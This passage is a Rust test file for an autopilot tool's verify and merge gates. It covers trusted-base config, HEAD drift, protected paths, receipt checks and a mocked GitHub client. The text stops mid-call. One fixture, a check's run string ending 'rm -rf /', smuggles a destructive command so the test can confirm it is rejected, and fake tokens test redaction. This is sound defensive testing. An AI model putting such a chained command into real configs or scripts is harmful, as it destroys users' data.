//! Ports of the JS Autopilot tests (`test/autopilot/*.test.mjs`) and the WORKFLOW.md
//! `metrics:` checks to the public `pdd_autopilot` API: verify-gate `external`/`perf` checks
//! with base trust, HEAD drift, `-z` paths, merge-gate decisions and lazy GitHub fetches,
//! post-merge health, breaker latch, WORKFLOW.md validation and default-branch detection,
//! claims, the stage runner, and tick outcomes.

use pdd_autopilot::breaker::{
    check_post_merge_health, clear_breaker_state, read_breaker_state, trip_circuit_breaker,
    PostMergeHealthInput,
};
use pdd_autopilot::claims::{GhApiError, GhClient};
use pdd_autopilot::merge_gate::{
    evaluate_merge_gate, execute_merge_gate, match_protected_paths, BreakItReceipt,
    EvaluateMergeGateInput, ExecuteMergeGateInput, GateReceipts, ReviewReceipt,
};
use pdd_autopilot::verify_gate::{
    detect_build_script_edits, run_verify_gate, verify_receipt_matches_head, RunVerifyGateOptions,
    VerifyCheckEntry, VerifyReceipt,
};
use pdd_autopilot::workflow::{
    is_valid_branch_ref, load_playbook, load_workflow, parse_yaml_frontmatter,
    read_bundled_playbook, validate_workflow_config, WorkflowConfig, IMMUTABLE_PROTECTED_PATHS,
};
use serde_json::{json, Map, Value};
use std::collections::BTreeMap;
use std::fs;
use std::os::unix::fs::{symlink, PermissionsExt};
use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::Mutex;
use tempfile::TempDir;

// ---------------------------------------------------------------------------
// Shared helpers
// ---------------------------------------------------------------------------

fn git(dir: &Path, args: &[&str]) -> String {
    let out = Command::new("git")
        .args(args)
        .current_dir(dir)
        .env("HOME", test_home())
        .env("GIT_CONFIG_GLOBAL", "/dev/null")
        .env("GIT_CONFIG_NOSYSTEM", "1")
        .env("GIT_AUTHOR_NAME", "Tester")
        .env("GIT_AUTHOR_EMAIL", "tester@example.com")
        .env("GIT_COMMITTER_NAME", "Tester")
        .env("GIT_COMMITTER_EMAIL", "tester@example.com")
        .output()
        .expect("git spawn");
    assert!(
        out.status.success(),
        "git {args:?} failed: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    String::from_utf8_lossy(&out.stdout).trim().to_string()
}

fn commit_all(dir: &Path, msg: &str) -> String {
    git(dir, &["add", "-A"]);
    git(dir, &["commit", "-q", "-m", msg]);
    git(dir, &["rev-parse", "HEAD"])
}

fn write(root: &Path, rel: &str, body: &str) {
    let p = root.join(rel);
    fs::create_dir_all(p.parent().unwrap()).unwrap();
    fs::write(p, body).unwrap();
}

/// A bare `origin` plus a clone-like repo on `branch` with `files`, pushed.
fn repo_with_origin(branch: &str, files: &[(&str, &str)]) -> (TempDir, PathBuf, PathBuf) {
    let tmp = TempDir::new().unwrap();
    let origin = tmp.path().join("origin.git");
    let repo = tmp.path().join("repo");
    fs::create_dir_all(&origin).unwrap();
    fs::create_dir_all(&repo).unwrap();
    git(&origin, &["init", "-q", "--bare", "-b", branch]);
    git(&repo, &["init", "-q", "-b", branch]);
    git(
        &repo,
        &["remote", "add", "origin", origin.to_str().unwrap()],
    );
    for (rel, body) in files {
        write(&repo, rel, body);
    }
    commit_all(&repo, "init");
    git(&repo, &["push", "-q", "-u", "origin", branch]);
    (tmp, repo, origin)
}

fn base_env() -> BTreeMap<String, String> {
    let mut env = BTreeMap::new();
    env.insert("PATH".into(), std::env::var("PATH").unwrap_or_default());
    env.insert("HOME".into(), test_home().to_string_lossy().into_owned());
    env.insert("GIT_CONFIG_GLOBAL".into(), "/dev/null".into());
    env.insert("GIT_CONFIG_NOSYSTEM".into(), "1".into());
    env
}

// One empty HOME for the whole test binary, so no test reads the real ~/.gitconfig or agent files.
fn test_home() -> &'static Path {
    static HOME: std::sync::OnceLock<TempDir> = std::sync::OnceLock::new();
    HOME.get_or_init(|| TempDir::new().unwrap()).path()
}

fn workflow_map() -> Map<String, Value> {
    parse_yaml_frontmatter(read_bundled_playbook("WORKFLOW.md").unwrap())
        .unwrap()
        .0
}

fn make_config(mode: &str, verify_cmd: &str, strategy: &str) -> WorkflowConfig {
    let mut fm = workflow_map();
    fm.insert("mode".into(), json!(mode));
    fm.insert("verify_command".into(), json!(verify_cmd));
    fm.insert("merge_strategy".into(), json!(strategy));
    validate_workflow_config(&fm).unwrap()
}

fn sha(ch: char) -> String {
    std::iter::repeat_n(ch, 40).collect()
}

fn worktree_count(repo: &Path) -> usize {
    git(repo, &["worktree", "list", "--porcelain"])
        .lines()
        .filter(|l| l.starts_with("worktree "))
        .count()
}

fn check<'a>(r: &'a VerifyReceipt, name: &str) -> Option<&'a VerifyCheckEntry> {
    r.checks.iter().find(|c| c.name == name)
}

fn gate(
    repo: &Path,
    head: &str,
    cfg: &WorkflowConfig,
    env: &BTreeMap<String, String>,
    approved: bool,
    base_wt: Option<&Path>,
) -> VerifyReceipt {
    run_verify_gate(&RunVerifyGateOptions {
        worktree_path: repo,
        base_ref: Some("main"),
        expected_head_sha: head,
        config: cfg,
        pdd_bin: None,
        review_before_exec_approved: approved,
        run_pdd_test: Some(false),
        run_pdd_prove: Some(false),
        timeout_ms: Some(20_000),
        env,
        base_worktree_path: base_wt,
        now_override_ms: Some(1_700_000_000_000),
    })
}

// ---------------------------------------------------------------------------
// gates-and-breaker.test.mjs: verify gate
// ---------------------------------------------------------------------------

/// PR B: `verify.external` and `verify.perf` come from the trusted base `pdd.json`, run
/// only for matching paths and host capabilities, compare base vs head samples in a temp
/// worktree that is removed again, and never see GH_TOKEN.
#[test]
fn verify_gate_external_and_perf_checks_use_base_trusted_pdd_json() {
    let pdd_json = json!({"verify": {
        "external": [
            {"id": "cli-e2e", "kind": "cli", "run": "sh scripts/cli.sh"},
            {"id": "web", "kind": "playwright", "when": ["ui/**"], "run": "sh scripts/web.sh", "needs": ["browser"]},
            {"id": "env-probe", "kind": "cli", "when": ["probe/**"], "run": "sh scripts/probe.sh"},
            {"id": "inject", "kind": "cli", "when": ["inject/**"], "run": "sh scripts/cli.sh; rm -rf /"}
        ],
        "perf": [{"id": "render-budget", "when": ["src/**"], "run": "sh scripts/bench.sh",
                  "metric": "json:render_ms", "max_regression_pct": 20, "min_delta_ms": 10, "samples": 3}]
    }});
    let (_tmp, repo, _origin) = repo_with_origin(
        "main",
        &[
            ("pdd.json", &pdd_json.to_string()),
            ("src/value.txt", "100"),
            ("ui/view.txt", "v1"),
            ("scripts/cli.sh", "echo cli-ok\n"),
            ("scripts/web.sh", "echo web-ok\n"),
            ("scripts/probe.sh", "[ -z \"$GH_TOKEN\" ] || exit 9\necho clean\n"),
            (
                "scripts/bench.sh",
                "v=$(cat src/value.txt)\n[ \"$v\" = crash ] && exit 7\necho \"{\\\"render_ms\\\": $v}\"\n",
            ),
        ],
    );
    let cfg = make_config("observe", "", "squash");
    let env = base_env();
    git(&repo, &["checkout", "-q", "-b", "feat"]);

    // Small change: external runs, the unmatched one does not, perf passes.
    write(&repo, "src/value.txt", "105");
    let head = commit_all(&repo, "small");
    let r = gate(&repo, &head, &cfg, &env, false, None);
    assert!(r.passed, "{:?}", r.checks);
    assert!(check(&r, "external:cli-e2e").unwrap().passed);
    assert!(check(&r, "external:web").is_none());
    let perf = check(&r, "perf:render-budget").unwrap();
    assert!(
        perf.passed && perf.summary.contains("base=100 head=105"),
        "{perf:?}"
    );
    assert_eq!(worktree_count(&repo), 1, "base worktree must be removed");

    // Big regression fails.
    write(&repo, "src/value.txt", "165");
    let head = commit_all(&repo, "slow");
    let r = gate(&repo, &head, &cfg, &env, false, None);
    let perf = check(&r, "perf:render-budget").unwrap();
    assert!(!r.passed && !perf.passed, "{perf:?}");
    assert!(perf.summary.contains("REGRESSION") && perf.summary.contains("head=165"));
    assert_eq!(worktree_count(&repo), 1);

    // A head-side pdd.json cannot loosen the budget: the base config still applies, and
    // without approval the edit holds before any external or perf command runs.
    let mut weak = pdd_json.clone();
    weak["verify"]["perf"][0]["max_regression_pct"] = json!(500);
    write(&repo, "pdd.json", &weak.to_string());
    let head = commit_all(&repo, "weaken budget");
    let r = gate(&repo, &head, &cfg, &env, true, None);
    let perf = check(&r, "perf:render-budget").unwrap();
    assert!(!r.passed && perf.summary.contains("REGRESSION"), "{perf:?}");
    let held = gate(&repo, &head, &cfg, &env, false, None);
    assert!(held.review_before_exec_required);
    assert!(held
        .untrusted_script_edits
        .contains(&"pdd.json".to_string()));
    assert!(!held
        .checks
        .iter()
        .any(|c| c.name.starts_with("external:") || c.name.starts_with("perf:")));

    // Missing capability, bad base worktree, failing head sample, GH_TOKEN, shell syntax.
    git(&repo, &["checkout", "-q", "-b", "caps", "origin/main"]);
    write(&repo, "ui/view.txt", "v2");
    write(&repo, "probe/x.txt", "x");
    write(&repo, "inject/x.txt", "x");
    let head = commit_all(&repo, "ui");
    let mut caps_env = env.clone();
    caps_env.insert("PDD_CAPABILITIES".into(), "!browser".into());
    caps_env.insert("GH_TOKEN".into(), format!("ghp_{}", "A".repeat(36)));
    let r = gate(&repo, &head, &cfg, &caps_env, false, None);
    let web = check(&r, "external:web").unwrap();
    assert!(!web.passed && web.summary.contains("missing host capability: browser"));
    assert!(
        check(&r, "external:env-probe").unwrap().passed,
        "{:?}",
        r.checks
    );
    let inject = check(&r, "external:inject").unwrap();
    assert!(!inject.passed && inject.summary.contains("shell metacharacter"));

    git(&repo, &["checkout", "-q", "-b", "crash", "origin/main"]);
    write(&repo, "src/value.txt", "crash");
    let head = commit_all(&repo, "crash");
    let r = gate(&repo, &head, &cfg, &env, false, None);
    let perf = check(&r, "perf:render-budget").unwrap();
    assert_eq!(perf.exit_code, Some(7));
    assert!(perf.summary.contains("head sample 1"), "{perf:?}");
    let r = gate(
        &repo,
        &head,
        &cfg,
        &env,
        false,
        Some(Path::new("/nonexistent/x")),
    );
    let perf = check(&r, "perf:render-budget").unwrap();
    assert!(!perf.passed && perf.summary.contains("invalid baseWorktreePath"));
    assert_eq!(worktree_count(&repo), 1);
}

/// V4/V8/Wave R2: a bad SHA, HEAD drift during the run, a symlinked `.git` and a dirty
/// tracked file fail closed; failure summaries are redacted and capped.
#[test]
fn verify_gate_head_drift_bad_sha_git_symlink_and_redacted_failures() {
    let (_tmp, repo, _origin) = repo_with_origin("main", &[("app.txt", "v1\n")]);
    git(&repo, &["checkout", "-q", "-b", "pdd/issue-5"]);
    write(&repo, "app.txt", "v2\n");
    write(&repo, "second.txt", "s\n");
    let head = commit_all(&repo, "fix");
    let env = base_env();
    let ok_cfg = make_config("observe", "true", "squash");

    let r = gate(&repo, "abc1234", &ok_cfg, &env, false, None);
    assert!(!r.passed);
    assert_eq!(r.checks[0].name, "preflight-sha");

    let drift = make_config("observe", "git checkout --quiet --detach HEAD~1", "squash");
    let r = gate(&repo, &head, &drift, &env, false, None);
    let last = r.checks.last().unwrap();
    assert!(!r.passed);
    assert_eq!(last.name, "git-head-post");
    assert!(last.summary.contains("HEAD SHA drifted"), "{last:?}");
    assert_eq!(r.head_sha.as_deref(), Some(head.as_str()));
    git(&repo, &["checkout", "-q", "pdd/issue-5"]);

    let tok = format!("ghp_{}", "Z9".repeat(18));
    let leak = make_config("observe", &format!("git {tok}"), "squash");
    let r = gate(&repo, &head, &leak, &env, false, None);
    let tests = check(&r, "repo-tests").unwrap();
    assert!(!tests.passed && tests.exit_code != Some(0));
    assert!(!tests.summary.contains(&tok) && !tests.command.contains(&tok));
    let noisy = make_config("observe", "git log --bogus-flag-xyz", "squash");
    let r = gate(&repo, &head, &noisy, &env, false, None);
    let tests = check(&r, "repo-tests").unwrap();
    assert!(tests.summary.lines().count() <= 12 && tests.summary.len() <= 1500);

    write(&repo, "app.txt", "dirty\n");
    let r = gate(&repo, &head, &ok_cfg, &env, false, None);
    assert!(!r.passed);
    assert!(check(&r, "git-status")
        .unwrap()
        .summary
        .contains("Working tree is dirty"));
    git(&repo, &["checkout", "--", "app.txt"]);

    fs::rename(repo.join(".git"), repo.join("realgit")).unwrap();
    symlink(repo.join("realgit"), repo.join(".git")).unwrap();
    let r = gate(&repo, &head, &ok_cfg, &env, false, None);
    assert!(!r.passed);
    assert_eq!(r.checks[0].name, "preflight-worktree");
    assert!(r.checks[0].summary.contains("must not be a symlink"));
}

/// Tier 4 C-01: changed paths come from `git diff -z`, so UTF-8 names are matched as
/// written even with `core.quotepath=true`.
#[test]
fn verify_gate_reads_utf8_and_backslash_paths_via_git_z() {
    let (_tmp, repo, _origin) = repo_with_origin("main", &[("app.txt", "v1\n")]);
    git(&repo, &["config", "core.quotepath", "true"]);
    let env = base_env();
    let cfg = make_config("observe", "true", "squash");
    for (i, (rel, held)) in [
        ("src/caf\u{e9}.rs", false),
        (".github/workflows/ci-\u{e9}.yml", true),
    ]
    .into_iter()
    .enumerate()
    {
        git(
            &repo,
            &["checkout", "-q", "-b", &format!("b{i}"), "origin/main"],
        );
        write(&repo, rel, "x\n");
        let head = commit_all(&repo, rel);
        let r = gate(&repo, &head, &cfg, &env, false, None);
        assert_eq!(r.review_before_exec_required, held, "{rel}: {:?}", r.checks);
        if held {
            assert_eq!(r.untrusted_script_edits, vec![rel.to_string()], "{rel}");
        } else {
            assert!(r.passed && r.untrusted_script_edits.is_empty(), "{rel}");
        }
    }
}

/// M1/L4 R3/V1/V9: protected-path and script-edit matching, CODEOWNERS (no exec hold but
/// still a merge hold), invalid paths and patterns, and receipt-vs-HEAD reasons.
#[test]
fn protected_paths_script_edits_and_receipt_reasons() {
    let s = |v: &[&str]| v.iter().map(|x| (*x).to_string()).collect::<Vec<_>>();
    let owners = match_protected_paths(&s(&[".github/CODEOWNERS", "CODEOWNERS"]), &[]);
    assert!(owners.protected);
    assert_eq!(owners.matched, s(&[".github/CODEOWNERS", "CODEOWNERS"]));
    assert!(
        !detect_build_script_edits(&s(&[".github/CODEOWNERS", "CODEOWNERS"]))
            .has_untrusted_script_edits
    );
    for (files, custom, protected) in [
        (&[".GITHUB/Workflows/ci.yml"][..], &[][..], true),
        (&["MAKEFILE"], &[], true),
        (&["./pdd.json"], &[], true),
        (&["src\\..\\package.json"], &[], true),
        (&["config/prod/caf\u{e9}.json"], &["config/prod/**"], true),
        (&["src/caf\u{e9}.rs"], &["config/prod/**"], false),
    ] {
        assert_eq!(
            match_protected_paths(&s(files), &s(custom)).protected,
            protected,
            "{files:?}"
        );
    }
    for bad in [
        "\".github/workflows/ci-\\303\\251.yml\"",
        "config/prod\n.json",
        "   ",
    ] {
        let r = match_protected_paths(&s(&[bad]), &[]);
        assert!(r.protected, "{bad:?}");
        assert_eq!(r.matched, s(&["<invalid-path>"]), "{bad:?}");
    }
    assert_eq!(
        match_protected_paths(&s(&["src/a.rs"]), &s(&["a/[b"])).matched,
        s(&["<invalid-protected-pattern>"])
    );

    let scripts = detect_build_script_edits(&s(&[
        ".github/workflows/ci.yml",
        "package.json",
        "WORKFLOW.md",
        "pdd.json",
    ]));
    assert_eq!(scripts.matched_files.len(), 4);
    for (file, held) in [
        ("packages/a/tools/x.js", true),
        ("test/helpers/h.js", true),
        (".husky/pre-commit", true),
        ("../x", true),
        ("/abs", true),
        ("src\\app.mjs", false),
        ("src/devtools/build.mjs", false),
    ] {
        assert_eq!(
            detect_build_script_edits(&s(&[file])).has_untrusted_script_edits,
            held,
            "{file}"
        );
    }

    let head = sha('a');
    let good = VerifyReceipt {
        head_sha: Some(head.clone()),
        base_sha: Some(sha('1')),
        checked_at: "2026-01-01T00:00:00Z".into(),
        passed: true,
        review_before_exec_required: false,
        untrusted_script_edits: Vec::new(),
        checks: vec![VerifyCheckEntry {
            name: "repo-tests".into(),
            command: "true".into(),
            exit_code: Some(0),
            duration_ms: 1,
            passed: true,
            summary: "ok".into(),
        }],
    };
    assert!(verify_receipt_matches_head(&good, &head).is_ok());
    assert_eq!(
        verify_receipt_matches_head(&good, "nope"),
        Err("invalid-head-sha")
    );
    type Change = Box<dyn Fn(&mut VerifyReceipt)>;
    let cases: Vec<(Change, &str)> = vec![
        (
            Box::new(|r| r.review_before_exec_required = true),
            "review-before-exec-required",
        ),
        (Box::new(|r| r.passed = false), "receipt-not-passed"),
        (
            Box::new(|r| r.head_sha = Some(sha('b'))),
            "head-sha-mismatch",
        ),
        (
            Box::new(|r| r.checks[0].exit_code = Some(1)),
            "invalid-or-failed-checks",
        ),
        (
            Box::new(|r| r.base_sha = Some("xyz".into())),
            "invalid-receipt-base-sha",
        ),
        (
            Box::new(|r| r.checked_at = "nope".into()),
            "invalid-checked-at",
        ),
    ];
    for (change, reason) in cases {
        let mut r = good.clone();
        change(&mut r);
        assert_eq!(verify_receipt_matches_head(&r, &head), Err(reason));
    }
}

// ---------------------------------------------------------------------------
// gates-and-breaker.test.mjs: merge gate
// ---------------------------------------------------------------------------

fn pull_json(head: &str) -> Value {
    json!({
        "number": 77, "state": "open", "draft": false, "merged": false, "merged_at": null,
        "mergeable": true, "mergeable_state": "clean",
        "head": { "sha": head, "ref": "pdd/issue-7", "repo": { "full_name": "acme/demo" } },
        "base": { "ref": "main", "repo": { "full_name": "acme/demo" } },
        "node_id": "PR_77"
    })
}

fn receipts(head: &str) -> GateReceipts {
    GateReceipts {
        verify: VerifyReceipt {
            head_sha: Some(head.to_string()),
            base_sha: Some(sha('1')),
            checked_at: "2026-01-01T00:00:00Z".into(),
            passed: true,
            review_before_exec_required: false,
            untrusted_script_edits: Vec::new(),
            checks: vec![VerifyCheckEntry {
                name: "git-status".into(),
                command: "git status".into(),
                exit_code: Some(0),
                duration_ms: 1,
                passed: true,
                summary: "ok".into(),
            }],
        },
        break_it: BreakItReceipt {
            head_sha: head.to_string(),
            passed: true,
        },
        review: ReviewReceipt {
            head_sha: head.to_string(),
            passed: true,
            verdict: Some("PASS".into()),
            must_fix: Vec::new(),
            advisory: Vec::new(),
            cross_family: true,
        },
    }
}

struct GateCase {
    pull: Value,
    receipts: Option<GateReceipts>,
    files: Vec<String>,
    checks: Vec<Value>,
    threads: Option<usize>,
    reruns: Option<i64>,
    mq: Option<bool>,
    sq: Option<bool>,
    mc: Option<bool>,
    verified: String,
}

impl GateCase {
    fn new() -> Self {
        let head = sha('a');
        Self {
            pull: pull_json(&head),
            receipts: Some(receipts(&head)),
            files: vec!["src/lib.rs".into()],
            checks: vec![json!({"name": "ci", "status": "completed", "conclusion": "success"})],
            threads: Some(0),
            reruns: Some(0),
            mq: Some(false),
            sq: Some(true),
            mc: Some(true),
            verified: head,
        }
    }

    fn decide(&self, cfg: &WorkflowConfig) -> (String, String) {
        let d = evaluate_merge_gate(&EvaluateMergeGateInput {
            pull: &self.pull,
            base_branch: "main",
            expected_repo: "acme/demo",
            verified_head_sha: &self.verified,
            changed_files: &self.files,
            config: cfg,
            receipts: self.receipts.as_ref(),
            checks: Some(&self.checks),
            unresolved_threads: self.threads,
            breaker_active: false,
            flake_reruns_used: self.reruns,
            merge_queue_enabled: self.mq,
            allow_squash_merge: self.sq,
            allow_merge_commit: self.mc,
        });
        (d.action, d.reason)
    }
}

/// M2/Tier 2: PR identity and receipt problems block with a named reason.
#[test]
fn merge_gate_blocks_on_pr_identity_and_receipt_problems() {
    let auto = make_config("auto", "true", "squash");
    type Change = Box<dyn Fn(&mut GateCase)>;
    let rows: Vec<(Change, &str)> = vec![
        (
            Box::new(|c| c.pull["state"] = json!("closed")),
            "pr-not-open",
        ),
        (
            Box::new(|c| c.pull["merged_at"] = json!("2026-01-01T00:00:00Z")),
            "pr-not-open",
        ),
        (Box::new(|c| c.pull["draft"] = json!(true)), "pr-is-draft"),
        (
            Box::new(|c| c.pull["base"]["ref"] = json!("dev")),
            "base-branch-mismatch",
        ),
        (
            Box::new(|c| c.pull["base"]["repo"]["full_name"] = json!("evil/demo")),
            "base-repo-mismatch",
        ),
        (
            Box::new(|c| c.pull["head"]["sha"] = json!(sha('b'))),
            "head-sha-mismatch",
        ),
        (
            Box::new(|c| c.pull["mergeable_state"] = json!("dirty")),
            "pr-merge-conflict",
        ),
        (
            Box::new(|c| c.verified = "abc".into()),
            "invalid-verified-head-sha",
        ),
        (Box::new(|c| c.receipts = None), "missing-receipts"),
        (
            Box::new(|c| c.receipts.as_mut().unwrap().break_it.passed = false),
            "break-it-not-passed",
        ),
        (
            Box::new(|c| c.receipts.as_mut().unwrap().break_it.head_sha = sha('b')),
            "break-it-sha-mismatch",
        ),
        (
            Box::new(|c| c.receipts.as_mut().unwrap().review.verdict = Some("FAIL".into())),
            "review-not-passed",
        ),
        (
            Box::new(|c| c.receipts.as_mut().unwrap().review.must_fix = vec![json!("x")]),
            "review-has-must-fix",
        ),
        (
            Box::new(|c| c.receipts.as_mut().unwrap().review.advisory = vec![json!("n"); 8]),
            "review-exceeds-findings-cap",
        ),
        (
            Box::new(|c| c.receipts.as_mut().unwrap().review.cross_family = false),
            "cross-family-review-required",
        ),
        (
            Box::new(|c| c.receipts.as_mut().unwrap().verify.passed = false),
            "receipt-not-passed",
        ),
        (Box::new(|c| c.threads = None), "unknown-unresolved-threads"),
        (
            Box::new(|c| c.threads = Some(1)),
            "unresolved-review-threads",
        ),
    ];
    for (change, reason) in rows {
        let mut c = GateCase::new();
        change(&mut c);
        assert_eq!(c.decide(&auto), ("blocked".into(), reason.into()));
    }
    let mut c = GateCase::new();
    c.receipts.as_mut().unwrap().review.advisory = vec![json!("n"); 7];
    assert_eq!(c.decide(&auto).0, "merge-squash");
    c.files = vec![".github/CODEOWNERS".into()];
    assert_eq!(c.decide(&auto).0, "held-protected");
}

/// M3/M8/Tier 3: CI check formats, flake rerun caps and allowed merge methods.
#[test]
fn merge_gate_ci_formats_flake_caps_and_merge_methods() {
    let ok = json!({"name": "ci", "status": "completed", "conclusion": "success"});
    let flaky = json!({"name": "t", "status": "completed", "conclusion": "failure",
                       "details_url": "https://github.com/acme/demo/actions/runs/500/job/901"});
    let squash = make_config("auto", "true", "squash");
    type Row<'a> = (Vec<Value>, Option<i64>, (&'a str, &'a str));
    let rows: Vec<Row> = vec![
        (vec![], Some(0), ("blocked", "no-ci-checks")),
        (
            vec![json!({"name": "ci", "status": "in_progress", "conclusion": null})],
            Some(0),
            ("blocked", "ci-checks-pending"),
        ),
        (
            vec![json!({"state": "pending"})],
            Some(0),
            ("blocked", "ci-checks-pending"),
        ),
        (
            vec![json!({"status": "completed", "conclusion": "action_required", "jobId": 9})],
            Some(0),
            ("blocked", "ci-checks-failed"),
        ),
        (
            vec![json!({"status": "completed", "conclusion": "cancelled", "id": 5})],
            Some(0),
            ("blocked", "ci-checks-failed"),
        ),
        (
            vec![ok.clone(), flaky.clone()],
            Some(0),
            ("rerun-flake", "retry-failed-ci-shard"),
        ),
        (
            vec![ok.clone(), flaky.clone()],
            Some(1),
            ("blocked", "flake-rerun-exhausted"),
        ),
        (
            vec![{
                let mut f = flaky.clone();
                f["rerunCount"] = json!(1);
                f
            }],
            Some(0),
            ("blocked", "flake-rerun-exhausted"),
        ),
        (
            vec![{
                let mut f = flaky.clone();
                f["run_attempt"] = json!(2);
                f
            }],
            Some(0),
            ("blocked", "flake-rerun-exhausted"),
        ),
        (
            vec![{
                let mut f = flaky.clone();
                f["rerunCount"] = json!(-1);
                f
            }],
            Some(0),
            ("blocked", "invalid-flake-rerun-count"),
        ),
        (
            vec![json!("not-an-object")],
            Some(0),
            ("blocked", "invalid-check-entry"),
        ),
        (
            vec![
                json!({"name": "unit", "passed": true}),
                json!({"state": "success"}),
            ],
            Some(0),
            ("merge-squash", "ready-for-squash-merge"),
        ),
    ];
    for (checks, reruns, want) in rows {
        let mut c = GateCase::new();
        c.checks = checks.clone();
        c.reruns = reruns;
        assert_eq!(
            c.decide(&squash),
            (want.0.into(), want.1.into()),
            "{checks:?}"
        );
    }

    for (strategy, mq, sq, mc, action) in [
        ("merge-queue", true, true, true, "enqueue-mq"),
        ("merge-queue", false, true, true, "merge-squash"),
        ("merge-queue", false, false, true, "merge-commit"),
        ("merge-queue", false, false, false, "blocked"),
        ("squash", false, false, true, "blocked"),
        ("merge", false, true, true, "merge-commit"),
        ("merge", false, true, false, "merge-squash"),
        ("merge", false, false, false, "blocked"),
    ] {
        let mut c = GateCase::new();
        (c.mq, c.sq, c.mc) = (Some(mq), Some(sq), Some(mc));
        let cfg = make_config("auto", "true", strategy);
        assert_eq!(
            c.decide(&cfg).0,
            action,
            "{strategy} mq={mq} sq={sq} mc={mc}"
        );
    }
}

struct RecordingGh {
    pull: Value,
    files: Value,
    check_runs: Value,
    meta: Value,
    enqueue: Value,
    pull_error: Option<String>,
    calls: Mutex<Vec<(String, String, Value)>>,
    gql: Mutex<Vec<Value>>,
}

impl RecordingGh {
    fn new(pull: Value) -> Self {
        Self {
            pull,
            files: json!([{"filename": "src/app.rs"}]),
            check_runs: json!({"check_runs": [{"name": "ci", "status": "completed", "conclusion": "success"}]}),
            meta: json!({"data": {"repository": {"squashMergeAllowed": true, "mergeCommitAllowed": true, "mergeQueue": null,
                "pullRequest": {"id": "PR_FETCHED_77", "reviewThreads": {"nodes": [{"isResolved": true}], "pageInfo": {"hasNextPage": false}}}}}}),
            enqueue: json!({"data": {"enqueuePullRequest": {"mergeQueueEntry": {"id": "MQE_77"}}}}),
            pull_error: None,
            calls: Mutex::new(Vec::new()),
            gql: Mutex::new(Vec::new()),
        }
    }

    fn mutations(&self) -> Vec<(String, String, Value)> {
        let calls = self.calls.lock().unwrap();
        calls.iter().filter(|c| c.0 != "GET").cloned().collect()
    }
}

impl GhClient for RecordingGh {
    fn rest(&self, method: &str, path: &str, body: Option<&Value>) -> Result<Value, GhApiError> {
        self.calls.lock().unwrap().push((
            method.into(),
            path.into(),
            body.cloned().unwrap_or(Value::Null),
        ));
        match (method, path) {
            ("GET", "repos/acme/demo/pulls/77") => match &self.pull_error {
                Some(msg) => Err(GhApiError::new(msg.clone(), Some(500), "x")),
                None => Ok(self.pull.clone()),
            },
            ("GET", "repos/acme/demo/pulls/77/files?per_page=100") => Ok(self.files.clone()),
            ("GET", p) if p.ends_with("/check-runs?per_page=100") => Ok(self.check_runs.clone()),
            ("PUT", "repos/acme/demo/pulls/77/merge") => {
                Ok(json!({"merged": true, "sha": sha('e')}))
            }
            _ => Ok(json!({})),
        }
    }

    fn graphql(&self, query: &str, variables: &Value) -> Result<Value, GhApiError> {
        self.gql
            .lock()
            .unwrap()
            .push(json!({"query": query, "variables": variables}));
        Ok(if query.contains("enqueuePullRequest") {
            self.enqueue.clone()
        } else {
            self.meta.clone()
        })
    }
}

fn exec_lazy(
    gh: &RecordingGh,
    cfg: &WorkflowConfig,
    checks: Option<&[Value]>,
) -> (String, String, bool) {
    let head = sha('a');
    let rc = receipts(&head);
    let r = execute_merge_gate(
        &ExecuteMergeGateInput {
            owner: "acme",
            repo: "demo",
            pr_number: 77,
            expected_head_sha: &head,
            base_branch: "main",
            config: cfg,
            receipts: Some(&rc),
            changed_files: None,
            checks,
            unresolved_threads: None,
            breaker_active: false,
            flake_reruns_used: None,
            merge_queue_enabled: None,
            allow_squash_merge: None,
            allow_merge_commit: None,
        },
        gh,
    );
    (r.action, r.reason, r.executed)
}

/// M4–M7: the merge gate fetches PR files, check runs and GraphQL metadata only when the
/// caller did not pass them, fails closed on truncated or malformed thread data, holds
/// renamed protected files, picks rerun endpoints and redacts errors.
#[test]
fn execute_merge_gate_lazy_fetches_and_fail_closed_metadata() {
    let auto_mq = make_config("auto", "true", "merge-queue");
    let mut no_node = pull_json(&sha('a'));
    no_node.as_object_mut().unwrap().remove("node_id");

    // Merge queue on the repo: lazy files + checks + meta, enqueue with the fetched PR id.
    let mut gh = RecordingGh::new(no_node.clone());
    gh.meta["data"]["repository"]["mergeQueue"] = json!({"id": "MQ_1"});
    assert_eq!(
        exec_lazy(&gh, &auto_mq, None),
        ("enqueue-mq".into(), "ready-for-merge-queue".into(), true)
    );
    let gql = gh.gql.lock().unwrap().clone();
    assert_eq!(gql.len(), 2);
    assert_eq!(
        gql[1]["variables"],
        json!({"pullRequestId": "PR_FETCHED_77", "expectedHeadOid": sha('a')})
    );
    assert!(gh
        .calls
        .lock()
        .unwrap()
        .iter()
        .any(|c| c.1 == "repos/acme/demo/pulls/77/files?per_page=100"));

    // Merge queue only on the PR node.
    let mut gh = RecordingGh::new(no_node.clone());
    gh.meta["data"]["repository"]["pullRequest"]["mergeQueue"] = json!({"id": "x"});
    assert_eq!(exec_lazy(&gh, &auto_mq, None).0, "enqueue-mq");

    // Merge flags from GraphQL: no queue, squash off -> merge commit PUT.
    let mut gh = RecordingGh::new(no_node.clone());
    gh.meta["data"]["repository"]["squashMergeAllowed"] = json!(false);
    assert_eq!(exec_lazy(&gh, &auto_mq, None).0, "merge-commit");
    let puts = gh.mutations();
    assert_eq!(puts.len(), 1);
    assert_eq!(puts[0].2, json!({"sha": sha('a'), "merge_method": "merge"}));

    // Thread metadata fails closed with no mutation.
    for (page_info, reason) in [
        (json!({"hasNextPage": true}), "review-threads-truncated"),
        (json!({"hasNextPage": "false"}), "invalid-pr-meta"),
        (Value::Null, "invalid-pr-meta"),
    ] {
        let mut gh = RecordingGh::new(no_node.clone());
        gh.meta["data"]["repository"]["pullRequest"]["reviewThreads"]["pageInfo"] = page_info;
        let (action, got, executed) = exec_lazy(&gh, &auto_mq, None);
        assert_eq!(
            (action.as_str(), got.as_str(), executed),
            ("blocked", reason, false)
        );
        assert!(gh.mutations().is_empty());
    }

    // A rename away from a protected path is still held.
    let mut gh = RecordingGh::new(no_node.clone());
    gh.files =
        json!([{"filename": "src/new.yml", "previous_filename": ".github/workflows/ci.yml"}]);
    assert_eq!(exec_lazy(&gh, &auto_mq, None).0, "held-protected");
    assert!(gh.mutations().is_empty() && gh.gql.lock().unwrap().len() == 1);

    // Head moved since verification.
    let mut moved = no_node.clone();
    moved["head"]["sha"] = json!(sha('b'));
    let gh = RecordingGh::new(moved);
    assert_eq!(
        exec_lazy(&gh, &auto_mq, None),
